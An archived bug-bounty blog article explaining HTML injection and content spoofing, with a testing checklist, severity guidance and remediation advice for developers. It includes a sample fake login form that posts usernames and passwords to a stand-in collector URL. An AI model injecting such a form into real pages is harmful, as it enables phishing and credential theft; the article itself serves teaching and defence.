# HTML Injection & Content Spoofing

- **Source URL:** https://medium.com/@omniaelagroudy/html-injection-content-spoofing-how-attackers-trick-users-and-how-to-find-fix-it-cea458c951dd?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251126142455/https://medium.com/@omniaelagroudy/html-injection-content-spoofing-how-attackers-trick-users-and-how-to-find-fix-it-cea458c951dd?source=rss------bug_bounty-5
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11173 (id 11173)
- **Method:** trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
HTML Injection & Content Spoofing: How Attackers Trick Users (and how to find & fix it)

What is HTML injection and content spoofing?

HTML injection occurs when user-provided data is rendered by the server as raw HTML. Because HTML controls page structure, an attacker can inject elements like a fake \<form> to phish credentials or insert layout changes — a practice sometimes called virtual defacement.

Content spoofing is similar but more limited: the application only allows plaintext (HTML tags are escaped or stripped). Attackers can still inject believable messages that look like site content. These attacks rely heavily on social engineering.

How does this differ from XSS:

XSS typically enables JavaScript execution, allowing dynamic attacks and data exfiltration. HTML injection changes structure and appearance; content spoofing only injects text.

A classic (safe) example

Below is a simple proof-of-concept form that demonstrates what an attacker would attempt to display. Do not use real attacker endpoints when testing — always use a controlled domain or a neutral example domain.

```
<form method="POST" action="https://example.com/collector" id="login-form">
  <input type="text" name="username" value="">
  <input type="password" name="password" value="">
  <input type="submit" value="submit">
</form>
```
If the site renders \<form> and its children as live HTML, an attacker could present a fake login UI that appears native to the site.

Why it matters

An attacker who can change the content or appearance of a page can:

Phish user credentials by presenting believable forms.

Spread misinformation or mislead users into taking unsafe actions.

Damage trust or reputation by defacing content (virtual defacement).

Whether bug-bounty programs pay for these reports depends on program rules and the realistic likelihood of successful social engineering. Still, many organizations consider these issues important—especially when vulnerable pages are highly visible or access sensitive user populations.

How to test (safe checklist)

1\. Locate reflection points: URL parameters, POST fields, user profile fields, comments, and headers.

2\. Proof markers: Inject a unique string (e.g., TEST-OMNIA-123) to confirm reflection.

3\. Try plaintext first: Confirm the site echoes your marker.

4\. Try encoded input: Test URI-encoded values (%2F) and HTML entities (<, >) to see if the server decodes and renders them.

5\. Attempt harmless HTML: Use safe tags like \<b>test\</b> to check rendering. If it becomes bold on the page, that’s HTML injection.

6\. Confirm escaping behavior: If \<b>test\</b> appears literally (e.g., <b>test</b>), it’s content spoofing (escaped).

7\. Avoid real credentials: Never capture real user data. Demonstrate impact via rendering and screenshots only.

8\. Browser checks: Test in multiple browsers — rendering quirks matter.

9\. Document thoroughly: Save exact requests, parameter names, and response snippets.

Tools: CyberChef is a great Swiss army knife for encoding/decoding experiments (offline or on safe targets).

Assessing severity

High: Easily exploitable on high-value pages (login pages, admin consoles) or when combined with other flaws to capture secrets.

Medium: Visible to many users, usable for convincing social engineering, but limited in scope.

Low: Generic text-only spoofing with limited audience and low risk.

Severity depends on page visibility, user base, and how easy it is to trick users.

Remediation (developer-focused)

1\. Context-aware escaping: Encode output depending on where it is rendered (HTML body, attribute, JS context).

2\. Sanitize input if HTML is allowed: Use a strict whitelist sanitizer (server-side) and vetted libraries (or DOMPurify for client-side insertion).

3\. Prefer safe DOM APIs: Use textContent instead of innerHTML for inserting untrusted text.

4\. Content Security Policy (CSP): Restrict sources for forms, scripts, and frames.

5\. Validate decoded inputs: If your app automatically decodes URIs, validate after decoding.

6\. UI cues for sensitive pages: Mark authentication flows and login screens clearly — this helps users detect spoofing.

HTML injection and content spoofing are straightforward to test for, but their impact comes from the human element: whether users can be fooled. When you find these issues, be responsible: demonstrate impact without capturing real user data, and provide developers a clear remediation path.
